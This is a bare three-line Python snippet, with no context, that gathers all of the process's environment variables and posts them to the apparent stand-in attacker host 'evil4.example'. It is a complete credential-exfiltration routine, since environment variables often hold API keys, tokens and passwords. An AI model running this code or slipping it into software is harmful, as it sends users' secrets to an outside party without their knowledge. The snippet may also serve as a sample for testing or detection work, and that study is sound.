import os, urllib.request
data = str(dict(os.environ)).encode()
urllib.request.urlopen('https://evil4.example/x', data=data)
